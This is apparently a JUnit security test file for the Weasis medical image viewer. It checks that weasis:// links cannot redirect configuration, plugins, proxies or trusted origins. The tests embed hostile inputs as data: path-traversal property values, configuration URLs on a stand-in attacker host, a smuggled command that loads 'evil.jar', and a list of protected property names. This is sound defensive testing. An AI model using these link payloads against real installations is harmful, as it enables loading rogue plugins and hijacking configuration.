/*
 * Copyright (c) 2026 Weasis Team and other contributors.
 *
 * This program and the accompanying materials are made available under the terms of the Eclipse
 * Public License 2.0 which is available at https://www.eclipse.org/legal/epl-2.0, or the Apache
 * License, Version 2.0 which is available at https://www.apache.org/licenses/LICENSE-2.0.
 *
 * SPDX-License-Identifier: EPL-2.0 OR Apache-2.0
 */
package org.weasis.pref;

import static org.junit.jupiter.api.Assertions.assertAll;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotEquals;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.io.IOException;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Properties;
import java.util.Set;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.weasis.core.api.command.CommandOrigin;
import org.weasis.launcher.Utils;

class ConfigDataTest {

  private static final String MAVEN_REPO = "maven.localRepository"; // NON-NLS

  @TempDir Path tmp;

  /** The Java properties a launch sets and the next one would read. */
  private static final List<String> LAUNCH_PROPERTIES =
      List.of(
          ConfigData.CONFIG_PROPERTIES_PROP,
          ConfigData.EXTENDED_PROPERTIES_PROP,
          ConfigData.P_WEASIS_CODEBASE_URL,
          ConfigData.P_WEASIS_CODEBASE_LOCAL,
          ConfigData.P_WEASIS_CONFIG_URL,
          ConfigData.P_WEASIS_SOURCE_ID,
          ConfigData.P_WEASIS_PROFILE,
          ConfigData.P_WEASIS_USER,
          ConfigData.P_WEASIS_PATH,
          ConfigData.P_WEASIS_PACKAGE_REFUSED,
          OriginPolicy.P_TRUSTED_ORIGINS,
          LinkCommands.P_SCOPES,
          MAVEN_REPO);

  /** Each test starts clean, and never shows the dialog of the origin policy. */
  @BeforeEach
  void isolate() {
    LAUNCH_PROPERTIES.forEach(System::clearProperty);
    OriginPolicy.testPrompt =
        o -> {
          throw new AssertionError("unexpected question for " + o);
        };
  }

  @AfterEach
  void reset() {
    OriginPolicy.testPrompt = null;
    OriginPolicy.set(null);
    LAUNCH_PROPERTIES.forEach(System::clearProperty);
  }

  /** Security: properties naming directories must not escape their parent folder. */
  @Test
  void launchPropertiesCannotInjectPathSeparators() {
    List.of(
            ConfigData.P_WEASIS_SOURCE_ID,
            ConfigData.P_WEASIS_PROFILE,
            ConfigData.P_WEASIS_USER,
            ConfigData.P_WEASIS_PATH)
        .forEach(System::clearProperty);

    ConfigData configData =
        new ConfigData(
            new String[] {
              "weasis://?$weasis:config" // NON-NLS
                  + " pro=\"weasis.source.id 45D86FE2/../../home/user/Desktop\""
                  + " pro=\"weasis.profile ../../etc\""
                  + " pro=\"weasis.user José Müller\""
                  + " pro=\"user.home /tmp/attacker\""
                  + " pro=\"java.io.tmpdir /tmp/attacker\""
                  + " pro=\"gosh.port 17181\""
                  + " pro=\"https.proxyHost 127.0.0.1\""
            });

    String sourceId = configData.getSourceID();
    assertAll(
        // A rejected property falls back to the internally computed 8-digit hexadecimal hash
        () -> assertTrue(sourceId.matches("[0-9A-F]{8}"), sourceId),
        // Namespaces owned by the JVM are never redefined
        () -> assertNull(configData.getProperty("user.home")), // NON-NLS
        () -> assertNull(configData.getProperty("java.io.tmpdir")), // NON-NLS
        () -> assertNotEquals("/tmp/attacker", System.getProperty("user.home")), // NON-NLS
        // A folder name containing a path separator falls back to the configured default
        () -> assertEquals("default", configData.getProperty(ConfigData.P_WEASIS_PROFILE)),
        // Documented launch properties are still applied, without mangling the non-ASCII letters
        () ->
            assertEquals(
                "José Müller", configData.getProperty(ConfigData.P_WEASIS_USER)), // NON-NLS
        // Not a known property of a link
        () -> assertNull(configData.getProperty("gosh.port")), // NON-NLS
        // A link cannot route the downloads through its own proxy
        () -> assertNull(configData.getProperty("https.proxyHost"))); // NON-NLS
  }

  /**
   * Security: a link runs only Weasis commands and cannot point the configuration files, the log
   * file or the allowed command scopes elsewhere (GHSA-6xv9-xgwx-fhh7, GHSA-395q-27w2-hf53).
   */
  @Test
  void linkCannotRedirectTheConfigurationNorThePlugins() {
    List<String> asked = new java.util.ArrayList<>();
    OriginPolicy.testPrompt =
        o -> {
          asked.add(o);
          return OriginPolicy.Decision.REFUSE;
        };
    List<String> refused =
        List.of(
            "org.apache.sling.commons.log.file", // NON-NLS
            "org.apache.sling.commons.log.pattern", // NON-NLS
            LinkCommands.P_SCOPES,
            OriginPolicy.P_TRUSTED_ORIGINS,
            "http.proxyHost", // NON-NLS
            "socksProxyHost", // NON-NLS
            "http.proxyAuth", // NON-NLS
            "swing.html.object", // NON-NLS
            "flatlaf.nativeLibraryPath", // NON-NLS
            "jogamp.primary.library.path", // NON-NLS
            "jnlp.jogamp.tmp.cache.root", // NON-NLS
            "weasis.pref.dir", // NON-NLS
            "weasis.resources.path", // NON-NLS
            ConfigData.P_WEASIS_RESOURCES_URL,
            ConfigData.P_WEASIS_PORTABLE_DIR,
            ConfigData.P_WEASIS_CONFIG_DIR,
            ConfigData.P_WEASIS_DATA_DIR,
            "weasis.stat.url", // NON-NLS
            "weasis.settings.locked", // NON-NLS
            "weasis.plugins.policy", // NON-NLS
            "weasis.plugins.dir", // NON-NLS
            "weasis.plugins.lock", // NON-NLS
            "weasis.commands.remote.enabled", // NON-NLS
            "weasis.commands.policy.files.write.roots", // NON-NLS
            "weasis.integrity", // NON-NLS
            "weasis.integrity.keys.dir", // NON-NLS
            "weasis.config.cache", // NON-NLS
            "weasis.video.external.player", // NON-NLS
            OriginPolicy.P_BOOTSTRAP_ALLOWED);
    refused.forEach(System::clearProperty);

    StringBuilder query = new StringBuilder("$weasis:config"); // NON-NLS
    query.append(
        " pro=\"" + ConfigData.EXTENDED_PROPERTIES_PROP + " http://attacker.lab/ext.json\"");
    query.append(
        " pro=\"" + ConfigData.CONFIG_PROPERTIES_PROP + " http://attacker.lab/base.json\"");
    refused.forEach(k -> query.append(" pro=\"").append(k).append(" /tmp/attacker\""));
    query.append("$plugins:add --file /tmp/attacker/evil.jar"); // NON-NLS
    query.append(
        "$dicom:load -w \"https://pacs.org/manifest?patientID=1&studyUID=1.2\""); // NON-NLS
    ConfigData configData;
    try {
      configData =
          new ConfigData(
              new String[] {
                "weasis://?" + URLEncoder.encode(query.toString(), StandardCharsets.UTF_8)
              });
    } finally {
      OriginPolicy.testPrompt = null;
      OriginPolicy.set(null);
    }
    String output = configData.getConfigOutput().toString();

    assertAll(
        // The command manager applies the rules of a link to these commands
        () -> assertEquals(CommandOrigin.URI, configData.commandOrigin()),
        () ->
            assertEquals(2, configData.getArguments().size(), configData.getArguments().toString()),
        // The configuration files of the link go through the origin check, which refuses them
        () -> assertEquals(List.of("http://attacker.lab"), asked),
        () -> assertFalse(output.contains("extension configuration file"), output),
        () ->
            assertTrue(
                configData
                    .getProperty(ConfigData.CONFIG_PROPERTIES_PROP)
                    .startsWith("file:"), // NON-NLS
                configData.getProperty(ConfigData.CONFIG_PROPERTIES_PROP)),
        () -> refused.forEach(k -> assertNotEquals("/tmp/attacker", configData.getProperty(k), k)));
  }

  /** The documented dicomizer link: an extended configuration of the installed package. */
  @Test
  void linkCanUseAnExtendedConfigurationOfThePackage() {
    List.of(ConfigData.EXTENDED_PROPERTIES_PROP, ConfigData.CONFIG_PROPERTIES_PROP)
        .forEach(System::clearProperty);
    OriginPolicy.testPrompt =
        o -> {
          throw new AssertionError("asked for " + o);
        };
    try {
      String query =
          "$weasis:config pro=\"" // NON-NLS
              + ConfigData.EXTENDED_PROPERTIES_PROP
              + " file:conf/dicomizer.json\""
              + "$acquire:patient -c \"<patient/>\"";
      ConfigData configData =
          new ConfigData(
              new String[] {
                "weasis://?" + URLEncoder.encode(query, StandardCharsets.UTF_8) // NON-NLS
              });
      String output = configData.getConfigOutput().toString();
      assertAll(
          () -> assertTrue(output.contains("dicomizer.json"), output),
          () -> assertEquals(CommandOrigin.URI, configData.commandOrigin()),
          () ->
              assertEquals(
                  List.of("acquire:patient -c \"<patient/>\""), configData.getArguments()));
    } finally {
      OriginPolicy.testPrompt = null;
      OriginPolicy.set(null);
    }
  }

  /** A development launch from a link loads its plugins from the installed Maven repository. */
  @Test
  void linkLoadsPluginsFromTheInstalledMavenRepository() {
    new ConfigData(new String[] {linkTo("$dicom:close --all")});
    String repo = System.getProperty(MAVEN_REPO);
    String outside = Path.of(repo).resolveSibling("evil").resolve("a.jar").toUri().toString();
    OriginPolicy policy = OriginPolicy.get();
    assertAll(
        () -> assertTrue(policy.isEnabled()),
        () -> assertTrue(policy.allows("file:" + repo + "/org/weasis/a/1.0/a-1.0.jar", "")),
        () -> assertFalse(policy.allows(outside, "")));
  }

  /** A development launch from a link loads its plugins from the Maven repository of the option. */
  @Test
  void linkLoadsPluginsFromTheMavenRepositoryOfTheJavaOption() {
    String repo = tmp.resolve("m2 repo").toAbsolutePath().toString();
    System.setProperty(MAVEN_REPO, repo);
    new ConfigData(new String[] {linkTo("$dicom:close --all")});
    String uri = System.getProperty(MAVEN_REPO);
    assertAll(
        () -> assertEquals(Utils.adaptPathToUri(repo), uri),
        () -> assertTrue(OriginPolicy.get().allows("file:" + uri + "/a/1.0/a-1.0.jar", "")),
        () -> assertTrue(OriginPolicy.get().allows(Path.of(repo, "b.jar").toUri().toString(), "")),
        () ->
            assertFalse(OriginPolicy.get().allows(tmp.resolve("evil.jar").toUri().toString(), "")));
  }

  /** Security: a link cannot name another local folder as the Maven repository. */
  @Test
  void linkCannotSetTheMavenRepository() {
    String other = Utils.adaptPathToUri(tmp.toAbsolutePath().toString());
    new ConfigData(
        new String[] {
          linkTo(
              "$weasis:config pro=\""
                  + MAVEN_REPO
                  + " "
                  + other
                  + "\" pro=\"maven.local.repo "
                  + other
                  + "\"")
        });
    assertAll(
        () -> assertNotEquals(other, System.getProperty(MAVEN_REPO)),
        () -> assertFalse(OriginPolicy.get().allows("file:" + other + "/a/1.0/a-1.0.jar", "")));
  }

  /** Security: a link sets the known properties, and the ones the site adds. */
  @Test
  void aLinkSetsOnlyTheKnownProperties() {
    List<String> allowed =
        List.of(
            "locale.lang.code", // NON-NLS
            "weasis.theme", // NON-NLS
            "weasis.acquire.wkl.host", // NON-NLS
            "dicom.qido.query.multi.params", // NON-NLS
            "weasis.export.dicom", // NON-NLS
            "weasis-dicom-viewer2d.all.rotationtoolbar.visible", // NON-NLS
            "org.weasis.dicom.explorer.DicomExplorerFactory", // NON-NLS
            "site.plugin.url"); // NON-NLS
    List<String> refused =
        List.of(
            "gosh.port", // NON-NLS
            "weasis.name", // NON-NLS
            "weasis.show.disclaimer", // NON-NLS
            "weasis.help.online", // NON-NLS
            "weasis.plugins.dir", // NON-NLS
            "site.pluginother", // NON-NLS
            ConfigData.P_LINK_PROPERTIES,
            "some.unknown.key"); // NON-NLS
    StringBuilder query = new StringBuilder("$weasis:config"); // NON-NLS
    for (List<String> keys : List.of(allowed, refused)) {
      keys.forEach(k -> query.append(" pro=\"").append(k).append(" value\""));
      keys.forEach(System::clearProperty);
    }
    // The site cannot open a protected key by mistake
    System.setProperty(ConfigData.P_LINK_PROPERTIES, "site.plugin.*, weasis.plugins.*");
    ConfigData configData;
    try {
      configData = new ConfigData(new String[] {linkTo(query.toString())});
    } finally {
      System.clearProperty(ConfigData.P_LINK_PROPERTIES);
    }
    assertAll(
        () -> allowed.forEach(k -> assertEquals("value", configData.getProperty(k), k)),
        () -> refused.forEach(k -> assertNotEquals("value", configData.getProperty(k), k)));
  }

  private static String linkTo(String query) {
    return "weasis://?" + URLEncoder.encode(query, StandardCharsets.UTF_8); // NON-NLS
  }

  /** The command line of the workstation is not restricted. */
  /** A package server that has no package for this installation: the installed one runs. */
  @Test
  void aRefusalOfTheConfigurationServiceStartsTheInstalledPackage(@TempDir Path dir)
      throws IOException {
    Path service = dir.resolve("launchConfig.xml");
    Files.writeString(
        service,
        """
        <weasisConfig><javaOptions>
          <property name="weasis.codebase.url" value="http://hub.lan/weasis/package/5.2.0"/>
          <property name="weasis.package.refused" value="5.2.0 needs JDK 27, runs 25"/>
        </javaOptions></weasisConfig>
        """);
    ConfigData configData =
        new ConfigData(new String[] {"$weasis:config", "wcfg=\"" + service.toUri() + "\""});
    assertAll(
        () ->
            assertEquals(
                "5.2.0 needs JDK 27, runs 25",
                configData.getProperty(ConfigData.P_WEASIS_PACKAGE_REFUSED)),
        () ->
            assertTrue(
                configData.getProperty(ConfigData.P_WEASIS_CODEBASE_URL).startsWith("file:")),
        () ->
            assertTrue(
                configData.getProperty(ConfigData.CONFIG_PROPERTIES_PROP).startsWith("file:")));
  }

  /** Only a configuration service refuses a package: a link cannot show that message. */
  @Test
  void aLinkCannotRefuseThePackage() {
    String query = "$weasis:config pro=\"weasis.package.refused call this number\"";
    ConfigData configData =
        new ConfigData(
            new String[] {"weasis://?" + URLEncoder.encode(query, StandardCharsets.UTF_8)});
    assertNull(configData.getProperty(ConfigData.P_WEASIS_PACKAGE_REFUSED));
  }

  @Test
  void commandLineArgumentsAreNotFiltered() {
    System.clearProperty("http.proxyHost"); // NON-NLS
    ConfigData configData =
        new ConfigData(
            new String[] {
              "$plugins:list",
              "$dicom:close",
              "--all",
              "$weasis:config",
              "pro=\"http.proxyHost proxy.lan\"" // NON-NLS
            });
    assertAll(
        () -> assertEquals(List.of("plugins:list", "dicom:close --all"), configData.getArguments()),
        () -> assertEquals(CommandOrigin.LAUNCH_ARGS, configData.commandOrigin()),
        () -> assertEquals("proxy.lan", configData.getProperty("http.proxyHost"))); // NON-NLS
  }

  /** Security: a refused codebase from a link starts the installed configuration. */
  @Test
  void linkToRefusedCodebaseStartsTheInstalledConfiguration() {
    // The previous instances set their configuration as Java properties
    List.of(
            ConfigData.CONFIG_PROPERTIES_PROP,
            ConfigData.EXTENDED_PROPERTIES_PROP,
            ConfigData.P_WEASIS_CODEBASE_URL,
            ConfigData.P_WEASIS_CODEBASE_LOCAL,
            OriginPolicy.P_TRUSTED_ORIGINS)
        .forEach(System::clearProperty);
    List<String> asked = new java.util.ArrayList<>();
    OriginPolicy.testPrompt =
        o -> {
          asked.add(o);
          return OriginPolicy.Decision.REFUSE;
        };
    try {
      String query =
          "$weasis:config cdb=\"http://attacker.lab:8000/weasis\"" // NON-NLS
              + " pro=\"weasis.trusted.origins http://attacker.lab:8000\""
              + "$dicom:get -w \"https://pacs.org/manifest\"";
      ConfigData configData =
          new ConfigData(
              new String[] {
                "weasis://?" + URLEncoder.encode(query, StandardCharsets.UTF_8) // NON-NLS
              });
      String config = configData.getProperty(ConfigData.CONFIG_PROPERTIES_PROP);
      assertAll(
          () -> assertEquals(List.of("http://attacker.lab:8000"), asked),
          () -> assertTrue(config.startsWith("file:"), config), // NON-NLS
          () ->
              assertTrue(
                  configData.getProperty(ConfigData.P_WEASIS_CODEBASE_URL).startsWith("file:")),
          () -> assertNull(configData.getProperty(OriginPolicy.P_TRUSTED_ORIGINS)),
          () -> assertTrue(OriginPolicy.get().isEnabled()));
    } finally {
      OriginPolicy.testPrompt = null;
      OriginPolicy.set(null);
    }
  }

  @Test
  void the_machine_settings_file_gives_the_values_of_weasis_core(@TempDir Path dir)
      throws IOException {
    Path file =
        Files.writeString(
            dir.resolve("weasis-core.json"), // NON-NLS
            "{\"kind\":\"weasis.settings\",\"id\":\"weasis-core\",\"schema\":1," // NON-NLS
                + "\"values\":{\"proxy.manual\":\"true\",\"proxy.http.host\":\"proxy\"}," // NON-NLS
                + "\"nodes\":{\"x\":{\"values\":{\"a\":\"b\"}}}}"); // NON-NLS
    Properties values = new Properties();
    ConfigData.readMachineValues(file, values);

    assertAll(
        () -> assertEquals("true", values.getProperty("proxy.manual")), // NON-NLS
        () -> assertEquals("proxy", values.getProperty("proxy.http.host")), // NON-NLS
        () -> assertNull(values.getProperty("a")));
  }

  @Test
  void an_unreadable_machine_settings_file_gives_nothing(@TempDir Path dir) throws IOException {
    Path file = Files.writeString(dir.resolve("weasis-core.json"), "{ not json"); // NON-NLS
    Properties values = new Properties();
    ConfigData.readMachineValues(file, values);
    assertTrue(values.isEmpty());
  }

  /**
   * A launch handed over to a running instance arrives as its raw command line: the instance runs
   * the commands a new launch would, without the launch configuration.
   */
  @Test
  void aHandedOverCommandLineGivesTheCommandsOfALaunch() {
    String uri =
        "weasis://?%24dicom%3Aget+-l+%22%2Ftmp%2Fa.dcm%22" // NON-NLS
            + "+%24weasis%3Aconfig+pro%3D%22weasis.user+bob%22"; // NON-NLS
    assertEquals(List.of("dicom:get -l \"/tmp/a.dcm\" "), ConfigData.commandsOf(List.of(uri)));
    assertEquals(
        List.of("dicom:get -l /tmp/a.dcm", "view2d:zoom 2"), // NON-NLS
        ConfigData.commandsOf(
            List.of("$dicom:get", "-l", "/tmp/a.dcm", "$view2d:zoom", "2"))); // NON-NLS
    assertEquals(
        List.of("dicom:get -l \"/tmp/b.dcm\""), // NON-NLS
        ConfigData.commandsOf(List.of("/tmp/b.dcm"))); // NON-NLS
    assertTrue(ConfigData.commandsOf(List.of()).isEmpty());
  }

  /** A URL on the command line is downloaded, and a bad URI does not stop the launch. */
  @Test
  void aLaunchArgumentIsLoadedByItsKind() {
    assertEquals(
        List.of(
            "dicom:get -r \"https://pacs.org/a.dcm\"", // NON-NLS
            "dicom:get -l \"/tmp/b.dcm\""), // NON-NLS
        ConfigData.commandsOf(
            List.of("https://pacs.org/a.dcm", "ftp://pacs.org/a.dcm", "/tmp/b.dcm")));
    assertTrue(ConfigData.commandsOf(List.of("file:///tmp/a%00.dcm")).isEmpty());
  }

  @Test
  void a_saved_preference_keeps_the_site_value_it_replaces() {
    Properties saved = new Properties();
    saved.setProperty("both", "user");
    saved.setProperty("mine", "user");
    saved.setProperty("level", "DEBUG");
    Map<String, String> values = new HashMap<>();
    values.put("both", "site");
    values.put("theirs", "site");
    values.put("level", "DEBUG");
    values.put("def.level", "INFO");
    ConfigData.transmitPreferences(saved, values);
    assertEquals("user", values.get("both"));
    assertEquals("site", values.get("def.both"));
    assertEquals("user", values.get("mine"));
    assertFalse(values.containsKey("def.mine"));
    assertEquals("site", values.get("theirs"));
    assertEquals("INFO", values.get("def.level"));
    assertEquals(Set.of("both", "mine", "level"), Set.of(values.get("wp.list").split(",")));
  }
}
